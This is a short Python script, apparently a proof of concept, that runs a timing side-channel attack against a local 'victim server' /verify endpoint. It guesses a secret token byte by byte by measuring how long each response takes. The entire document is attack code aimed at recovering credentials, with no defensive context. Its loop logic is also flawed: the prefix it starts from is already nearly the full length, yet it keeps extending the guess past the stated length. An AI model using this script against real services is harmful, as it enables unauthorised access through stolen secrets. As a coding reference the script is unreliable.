import requests
import time

url = "http://127.0.0.1:5000/verify"  # URL of the victim server
known_token = b"verysecuretoken"
charset = b"abcdefghijklmnopqrstuvwxyz0123456789"  # Possible characters
target_length = 16  # Length of the secret token

for i in range(target_length):
    max_time = 0
    next_byte = None
    for char in charset:
        test_token = known_token + bytes([char]) + b"a" * (target_length - len(known_token) - 1)
        payload = {"token": test_token.decode()}
        
        start = time.time()
        response = requests.post(url, json=payload)
        elapsed = time.time() - start
        
        if elapsed > max_time:
            max_time = elapsed
            next_byte = char
    known_token += bytes([next_byte])
    print(f"Progress: {known_token.decode()}")
